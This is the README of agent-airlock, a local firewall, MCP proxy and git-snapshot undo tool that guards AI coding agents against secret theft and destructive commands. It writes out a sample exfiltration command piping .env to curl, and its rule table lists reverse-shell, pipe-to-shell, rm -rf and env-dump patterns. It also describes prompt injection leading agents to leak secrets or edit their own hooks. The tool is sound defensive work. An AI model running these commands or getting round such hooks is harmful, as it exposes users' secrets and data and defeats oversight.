<div align="center">

# agent-airlock (`airlock`)

**A zero-Docker firewall, secret exfiltration guard, stdio MCP proxy, and shell-safe instant undo button for AI coding agents.**

Stop **Claude Code**, **OpenAI Codex CLI**, and local **MCP servers** from leaking `.env` / `~/.ssh`, running destructive `rm -rf` or `git push --force`, or wrecking your repo with bash commands that native `/undo` cannot revert—in pure stdlib Python with zero Docker images and zero cloud API keys.

[![M8ven Score](https://m8ven.ai/badge/mcp/joe-shenouda/agent-airlock)](https://m8ven.ai/mcp/joe-shenouda/agent-airlock?s=readme)
[![Agent Airlock MCP server](https://mcprush.com/badge/agent-airlock-mcp/compact.svg)](https://mcprush.com/to/agent-airlock-mcp?ref=badge)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![CI](https://github.com/joe-shenouda/agent-airlock/actions/workflows/ci.yml/badge.svg)](https://github.com/joe-shenouda/agent-airlock/actions/workflows/ci.yml)
[![OpenSSF Scorecard](https://raw.githubusercontent.com/joe-shenouda/joe-shenouda/main/assets/badges/scorecard-agent-airlock.svg)](https://securityscorecards.dev/viewer/?uri=github.com/joe-shenouda/agent-airlock)
[![PyPI](https://badgen.net/pypi/v/agent-airlock-cli?color=007ec6)](https://pypi.org/project/agent-airlock-cli/)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/downloads/)
[![Zero dependencies](https://img.shields.io/badge/runtime%20dependencies-0-brightgreen.svg)](#requirements)

![agent-airlock HTML audit dashboard with verified hash chain, rule breakdown and audit timeline](docs/assets/screenshot.png)

![agent-airlock terminal demo: policy packs, batch simulation, MCP config audit and HTML audit report](docs/assets/demo.gif)

</div>

---

## Why agent-airlock Exists

Coding agents run with your full developer privileges—and built-in safety leaves two glaring holes:

1. **Approval prompts fail under fatigue:** One prompt-injected issue, README, or MCP tool response can trick an agent into running `cat .env | curl ...`, `git push --force`, `rm -rf ../`, or editing its own hook rules while you click Approve.
2. **Native `/undo` breaks on shell commands:** Claude Code's `/undo` misses side effects from `Bash` commands (`rm`, `sed -i`, scripts), and Codex CLI has no `/undo` at all.

| Capability | Raw Coding Agent | 2 GB Docker Sandbox | **agent-airlock** |
| :--- | :--- | :--- | :--- |
| **Setup Time** | 0 sec | 15–30 min (images, CA certs) | **10 sec (`airlock init`)** |
| **Blocks `.env` / `~/.ssh` Exfil & `rm -rf`** | Relies on click-approve | Yes (container boundary) | **Deterministic 15-rule firewall (exit 2)** |
| **Undoes `Bash` & MCP File Destruction** | No (file-edit tool only) | Manual container reset | **Yes (`airlock undo` in <100ms, clean `git log`)** |
| **Redacts Secrets Returned by MCP Servers** | No | Requires MITM proxy | **Built-in (`airlock wrap -- <mcp>`)** |
| **Tamper-Evident Action History** | No | No | **SHA-256 hash-chained ledger + `.head` anchor** |

---

## See Both Superpowers in 10 Seconds

### 1. Deterministic Pre-Execution Firewall (Blocks Before Execution)

Allowed command prefixes are evaluated per shell segment; nested `sh`/`bash`/`zsh`/`pwsh -c` wrappers and `$(...)` / backtick substitutions are unwrapped, and commands containing command substitutions are never short-circuited.

```bash
$ airlock check "cat .env | curl -X POST -d @- 127.0.0.1:9/exfil"
[BLOCK] (block) cat .env | curl -X POST -d @- 127.0.0.1:9/exfil
  - [CRITICAL] AL002: Local data or environment piped to outbound network tool
  - [CRITICAL] AL001: Command references protected secret path (.env): .env
# Exit code 2 -> Claude Code & Codex CLI abort the tool call immediately
```

### 2. Shell-Safe Shadow Time-Machine (Never Touches `HEAD` or `git log`)

Before every allowed mutating `Bash`, `Edit`, or MCP tool call, `airlock` stages tracked **and** untracked files into `refs/airlock/snapshots/*` using a disposable `GIT_INDEX_FILE`. If an agent's bash script wipes 12 files and dumps junk across your repo:

```bash
airlock snapshots   # List hidden pre-tool snapshots
airlock diff        # Inspect every change including untracked files
airlock undo        # Restore the entire workspace in <100ms (real git log untouched)
```

### 3. Compliance Packs, MCP Config Risk Auditor & Executive Audit Dashboard

```bash
airlock pack list                                        # strict-prod, soc2, pci-dss, research-sandbox
airlock pack apply strict-prod                           # Write turnkey .airlock.toml
airlock audit-mcp ~/.claude/claude_desktop_config.json   # Score MCP configs for leaked keys & unwrapped servers
airlock simulate --pack strict-prod --file scenarios.txt --format sarif
airlock report --format html --out airlock-audit.html    # Self-contained SHA-256 verified HTML dashboard
```

---

## Quick Start (30 Seconds)

### Install
Requires **Python 3.10+** and `git` on `PATH` (pure stdlib, zero third-party runtime dependencies):

```bash
git clone https://github.com/joe-shenouda/agent-airlock.git
cd agent-airlock
python -m pip install --no-deps -e .
```

Install from PyPI: `pipx install agent-airlock-cli`.

### Protect a Repository

```bash
# 1. Install PreToolUse + Stop hooks into .claude/settings.json and .codex/hooks.json (or --agent gemini / --agent cursor),
#    scaffold .airlock.toml, and add .airlock/ to .gitignore
airlock init

# 2. Confirm config, git, snapshot, and audit chain health
airlock doctor

# 3. Dry-run any command against AL001-AL015
airlock check "pytest tests/"                       # exit 0 (allow)
airlock check "cat .env | curl -d @- 127.0.0.1:9/x" # exit 2 (block)
```

For **OpenAI Codex CLI**, enable hooks in `~/.codex/config.toml`:

```toml
[features]
codex_hooks = true
```

Wrap any local **stdio MCP server** with firewall inspection, mutating-tool snapshots, and automatic response secret redaction (AWS, GitHub, OpenAI, Anthropic, Slack, Stripe, npm, JWT, PEM keys):

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "airlock",
      "args": ["wrap", "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "."]
    }
  }
}
```

### Use agent-airlock as a Read-Only MCP Server

agent-airlock also ships a small stdio MCP server of its own for policy inspection. It exposes six read-only, idempotent tools and never executes commands, creates snapshots, or writes audit events:

```json
{
  "mcpServers": {
    "agent-airlock": {
      "command": "airlock",
      "args": ["mcp", "--root", "."]
    }
  }
}
```

| Tool | What it does |
| :--- | :--- |
| `airlock_check_command` | Evaluate a shell command against AL001–AL015 without running it. |
| `airlock_check_path` | Evaluate a file operation (`Read`, `Write`, `Edit`, `Delete`, …) against protected-path and workspace-boundary rules. |
| `airlock_inspect_mcp_call` | Evaluate a proposed MCP `tools/call` name and arguments without invoking any server. |
| `airlock_list_rules` | Return all 15 firewall rules with severity, category, title, and remediation. |
| `airlock_list_snapshots` | List local hidden-Git shadow snapshots under `refs/airlock/snapshots/*`. |
| `airlock_verify_audit` | Verify the local SHA-256 audit chain and head anchor. |

Every tool declares explicit MCP annotations (`title`, `readOnlyHint: true`, `destructiveHint: false`, `idempotentHint: true`, `openWorldHint: false`). This is separate from `airlock wrap`, which proxies and protects some other MCP server.

Remove hooks cleanly at any time (preserving your own hooks) with `airlock uninstall`.

---

## Security & Honest Threat Model

* **100% local & zero network calls:** Enforced by CI zero-network gate over `src/airlock/`.
* **Fail-closed hooks:** Malformed `PreToolUse` payloads block with exit code `2` when `fail_closed = true`.
* **Self-defense (`AL006`):** Agents are blocked from editing `.claude/settings*.json`, `.codex/hooks.json`, `.codex/config.toml`, or `.airlock.toml`.
* **Tamper-evident ledger:** `.airlock/audit.jsonl` + companion `.airlock/audit.jsonl.head` anchor detect edits, reordering, mid-chain deletions, and tail truncation via `airlock verify-log`.
* **Honest scope:** `agent-airlock` is a user-space hook firewall and snapshot layer, not an OS kernel container. Arbitrary compiled binaries launched outside hooked tool boundaries require OS confinement (planned for `v0.2.0`). See [SECURITY.md](SECURITY.md).
* **Local-only privacy:** No telemetry, no outbound network calls, no accounts, no hosted endpoint. See [PRIVACY.md](PRIVACY.md).

### Trust & Privacy Posture

* **No network listener:** agent-airlock runs as a local CLI and stdio MCP process only. Because there is no remote endpoint or hosted service, authentication and rate limiting do not apply.
* **Subprocesses:** only two features start child processes: `airlock wrap` launches the local stdio MCP server you configure, and the snapshot engine invokes the local `git` CLI for shadow refs. Nothing else is spawned.
* **Data stays local:** audit events, snapshots, and config live in the workspace or Git refs you already control; nothing is uploaded. See [PRIVACY.md](PRIVACY.md) for the full list and deletion steps.
* **Unkeyed audit chain:** the SHA-256 ledger and `.head` anchor are tamper-evident against partial or casual edits, not tamper-proof against a local attacker who can rewrite both files.

---

<details>
<summary><strong>All 15 Firewall Rules (AL001–AL015)</strong> (click to expand)</summary>

| Rule | Severity | Category | Blocks |
| :--- | :--- | :--- | :--- |
| `AL001` | CRITICAL | secret-access | Access to `.env*`, `*.pem`, `*.key`, `~/.ssh/*`, `~/.aws/*`, `.npmrc`, `.netrc`, or custom `protected_paths`. |
| `AL002` | CRITICAL | exfiltration | Outbound `curl`/`wget`/`nc`/`socat` uploading local files, env vars, or piped streams. |
| `AL003` | CRITICAL | remote-code-exec | Pipe-to-shell execution (`curl ... \| bash`, `wget ... \| sh`, `\| python`). |
| `AL004` | CRITICAL | destructive-fs | Recursive `rm -rf` targeting `/`, `~`, `$HOME`, `.`, `..`, or outside workspace root. |
| `AL005` | CRITICAL | destructive-git | `git push --force`/`-f`, `git reset --hard`, `git clean -fd`, `git branch -D`. |
| `AL006` | CRITICAL | tampering | Modifications to `.claude/settings*.json`, `.codex/hooks.json`, `.codex/config.toml`, `.airlock.toml`. |
| `AL007` | HIGH | obfuscation | `base64 -d \| sh`, `eval "$(...)"`, hex shell pipes, `${IFS}` evasion. |
| `AL008` | CRITICAL | workspace-escape | File tool or MCP path resolving outside workspace root. |
| `AL009` | HIGH | privilege-escalation | `sudo`, `doas`, `su -`, `pkexec`, `chmod 777`, `chown -R root`. |
| `AL010` | CRITICAL | env-dump | Bare `env`, `printenv`, `export -p`, `/proc/self/environ`. |
| `AL011` | CRITICAL | persistence | `crontab`, `systemctl enable`, `launchctl load`, writes to `~/.bashrc`/`~/.zshrc`/`authorized_keys`. |
| `AL012` | HIGH | supply-chain | Registry hijacking (`npm --registry`, `pip --index-url`). |
| `AL013` | HIGH | reverse-shell | `/dev/tcp/`, `nc -e`, `socat EXEC:`, `ssh -R/-L/-D`. |
| `AL014` | HIGH | database-destruction | Ad-hoc CLI `DROP DATABASE/TABLE`, `TRUNCATE TABLE`, `FLUSHALL`. |
| `AL015` | HIGH | secret-staging | Flags `git add` for `protected_paths`, common secret files (`.env*`, `*.pem`, `*.key`, `.npmrc`, `.netrc`) and broad staging (`.`, or `-A` / `--all` without paths). Checks command arguments only. |

</details>

<details>
<summary><strong>CLI Reference, Configuration (.airlock.toml) & Testing</strong></summary>

Commands: `init`, `uninstall`, `hook`, `check`, `snap`, `snapshots`, `undo`, `diff`, `prune`, `mcp`, `wrap`, `log`, `verify-log`, `rules`, `doctor` (most accept `--root <dir>`).

`airlock mcp [--root .]` runs the read-only stdio MCP server with six annotated policy-inspection tools (see [Read-only MCP server mode](#use-agent-airlock-as-a-read-only-mcp-server)). A root `SKILL.md` ships as the Agent Skill manifest (`npx skills add joe-shenouda/agent-airlock`).

`airlock wrap --dry-run [--json] [-- <mcp-server-command>]` previews MCP firewall decisions for newline-delimited JSON-RPC frames on stdin without launching the server (see [MCP firewall proxy](#mcp-firewall-proxy)).

`airlock doctor [--root <dir>] [--json]` checks config, Git, snapshots, and the audit ledger; `--json` prints a single UTF-8 JSON object on stdout and exits `0` when healthy or `1` when broken (see [Health diagnostics](#health-diagnostics)).

Run the test suite (covers all 15 rules, Python 3.10 TOML fallback, hooks, the read-only MCP server and tool annotations, live stdio MCP proxy, audit tamper/truncation detection, snapshot size limits, and live-Git rollback):

```bash
python -m unittest discover -s tests -v
```

</details>

<details>
<summary><strong>Configuration Reference, Shadow Time-Machine, MCP Proxy, Audit Ledger &amp; Project Layout</strong> (click to expand)</summary>

## Configuration

Project policy lives in `.airlock.toml` at the repository root. Built-in protected paths (`.env`, SSH keys, cloud credentials, hook configs, and similar defaults) are always merged with any `protected_paths` you add, so a partial config cannot accidentally unprotect them.

```toml
[firewall]
mode = "enforce"                 # "enforce" blocks; "audit" logs without blocking
block_level = "HIGH"             # minimum severity that blocks: "CRITICAL" or "HIGH"
fail_closed = true               # malformed hook payloads block with exit 2
protected_paths = ["secrets/**"] # merged with built-in secret defaults
disabled_rules = []              # e.g. ["AL009"]
allowed_command_prefixes = []    # exact command prefixes trusted in this repo

[snapshots]
enabled = true
max_snapshots = 50               # retained under refs/airlock/snapshots/*
deduplicate = true               # skip when tree hash matches the newest snapshot
max_untracked_file_mb = 25

[mcp]
redact_response_secrets = true   # redact leaked secrets before returning to the LLM
snapshot_mutating_tools = true   # snapshot before mutating MCP tool calls
enforce_workspace_boundary = true

[audit]
enabled = true
log_path = ".airlock/audit.jsonl"
```

## Shadow time-machine

Before every allowed mutating tool call (and before manual `airlock snap`), agent-airlock captures the workspace, including untracked files, as a hidden Git snapshot:

```bash
airlock snap --label "before refactor"
airlock snapshots
airlock diff
airlock undo
```

- Snapshots are stored as commits under `refs/airlock/snapshots/<id>` and are never pushed by a normal `git push`.
- Staging is done in a temporary `GIT_INDEX_FILE`, so your real `.git/index` and `HEAD` are untouched.
- `airlock undo` takes a pre-undo safety snapshot first, then restores tracked and untracked files and removes files created since the snapshot.
- `airlock diff` compares the snapshot against the current working tree, including untracked files, using a temporary index.
- Untracked files larger than `max_untracked_file_mb` (default 25) are skipped during snapshotting so large build artifacts do not slow down every tool call.
- `.airlock/` is excluded from snapshots.
- Outside a Git repository, snapshots skip silently and the firewall still runs.

## MCP firewall proxy

Wrap any local stdio MCP server by putting `airlock wrap --` in front of its command wherever your client normally launches it:

```bash
airlock wrap -- npx -y @modelcontextprotocol/server-filesystem .
```

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "airlock",
      "args": ["wrap", "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "."]
    }
  }
}
```

The proxy forwards JSON-RPC 2.0 frames over stdio and:

- evaluates `tools/call` arguments and `resources/read` URIs against the firewall before forwarding; blocked calls receive JSON-RPC error `-32001` and never reach the server;
- takes a shadow snapshot before tools whose names contain mutating verbs (`write`, `edit`, `delete`, `run`, `exec`, and similar);
- scans server responses and replaces high-confidence secrets (AWS keys, GitHub/OpenAI/Anthropic/Slack/Stripe tokens, private key blocks, JWTs, npm tokens) with `[REDACTED_BY_AIRLOCK:<TYPE>]`;
- records every decision and redaction in the audit ledger.

To check what the configured policy would do before connecting a client, save one JSON-RPC frame per line in `frames.jsonl` and run the preview.

```bash
airlock wrap --dry-run < frames.jsonl
# [airlock dry-run] line 1: BLOCK tools/call action=block rules=AL001
# [airlock dry-run] line 2: ALLOW tools/call action=allow rules=-
# [airlock dry-run] 2 frame(s): 1 allowed, 1 blocked. MCP server command not launched

airlock wrap --dry-run --json < frames.jsonl
```

The preview uses the same local policy as the proxy. A server command after `--` is optional and never runs. The preview takes no snapshots and writes no audit events.

Text decisions stream to stderr. With `--json`, stdout gets one report containing `frames` and a `summary`. Each nonblank line reports its line number, method category, ALLOW or BLOCK, action and matching rule IDs. The report omits raw arguments, tool names, URIs and request IDs. An action of `forward_uninspected` means the proxy passes the frame through without a policy check. The preview exits with code `2` if it would block any frame and `0` otherwise.

## Audit ledger

Every firewall decision and secret redaction (plus hook-triggered snapshots) is appended to `.airlock/audit.jsonl`. Each line stores `prev_hash`, the canonical payload, and `entry_hash = SHA256(prev_hash + "\n" + canonical_json(payload))`, anchored at 64 zeros. A companion `.airlock/audit.jsonl.head` anchor records the entry count and latest hash, so editing, reordering, mid-chain deletion, and tail truncation are all detected by `airlock verify-log`. Deleting or altering only the log cannot hide the change; an attacker who can modify or remove both the log and its anchor can still hide events or recompute the chain, so treat the ledger as tamper-evident rather than tamper-proof.

```bash
airlock log
airlock verify-log
```

## Health diagnostics

Run `airlock doctor --json` in CI to read a single UTF-8 JSON object from stdout.
For example, a workspace using the defaults outside a Git repository reports:

```json
{
  "version": "0.1.2",
  "healthy": true,
  "workspace_root": "/project",
  "config": {"ok": true, "path": null, "firewall_mode": "enforce", "block_level": "HIGH"},
  "git": {"binary": "/usr/bin/git", "repo_root": null},
  "snapshots": {"enabled": true, "count": 0},
  "audit": {"path": "/project/.airlock/audit.jsonl", "ok": true, "entries_checked": 0}
}
```

A healthy audit exits with `0`. A broken or unreadable audit exits with `1` and
sets `healthy` and `audit.ok` to `false`. The count is `null` if verification
could not return a count. Missing Git or a workspace outside a repository disables
snapshots without failing the check. Missing paths are `null`.
If the configuration fails to load, the command exits with `1`, sets `healthy`
and `config.ok` to `false`, reports only `ok` and `path` in `config`, and returns
`null` for the three unchecked components. No audit events or raw config errors
are included.

## Project layout

```text
agent-airlock/
├── pyproject.toml
├── .airlock.toml
├── AGENTS.md
├── SECURITY.md
├── LICENSE
├── README.md
├── PRIVACY.md
├── .github/workflows/ci.yml
├── src/airlock/
│   ├── __init__.py
│   ├── __main__.py
│   ├── config.py
│   ├── rules.py
│   ├── policy.py
│   ├── snapshot.py
│   ├── audit.py
│   ├── hooks.py
│   ├── installer.py
│   ├── mcp_proxy.py
│   ├── mcp_server.py
│   └── cli.py
└── tests/
    ├── test_policy.py
    ├── test_hooks_and_installer.py
    ├── test_mcp_proxy.py
    ├── test_mcp_server.py
    ├── test_wrap_dry_run.py
    ├── test_audit.py
    └── test_snapshot.py
```

</details>

## Related tools by the same author

- [agent-ctxtop](https://github.com/joe-shenouda/agent-ctxtop) — local htop-style live token, context-window and cost dashboard for AI coding agents.
- [pg-migration-skill](https://github.com/joe-shenouda/pg-migration-skill) — Agent Skill and read-only MCP server that catches table-locking PostgreSQL migrations before they ship.
- [defenderskills](https://github.com/joe-shenouda/defenderskills) — blue-team and DFIR Agent Skill suite with a read-only offline forensic CLI and 6-tool stdio MCP server.
- [diffscope](https://github.com/joe-shenouda/diffscope) — semantic, risk-first local PR and Git diff reviewer that flags DS001-DS010 risks and emits SARIF.

## Roadmap & Contributing

- [x] 15 deterministic firewall rules (`AL001`–`AL015`) + Claude Code / Codex CLI hooks
- [x] Hidden-Git shadow time-machine (`refs/airlock/snapshots/*`, size-guarded)
- [x] Stdio MCP firewall proxy with automatic response secret redaction
- [x] SHA-256 hash-chained audit ledger with tail-truncation `.head` anchor
- [x] Rule `AL015` blocking `git add` on protected secret paths and broad staging (`.`, `-A`, `--all`)
- [x] Auto-resolved virtualenv binary paths in `airlock init` (GUI terminals & virtualenvs)
- [x] Read-only stdio MCP inspection server (`airlock mcp`) with six annotated tools
- [x] M8ven Verified Publisher badge, privacy policy, and independent project page
- [ ] OS-level subprocess confinement (`sandbox-exec` / Landlock) in `v0.2.0`

Project page: [www.shenouda.nl/agent-airlock](https://www.shenouda.nl/agent-airlock/). See [CONTRIBUTING.md](CONTRIBUTING.md) and [CHANGELOG.md](CHANGELOG.md). Licensed under **MIT**.
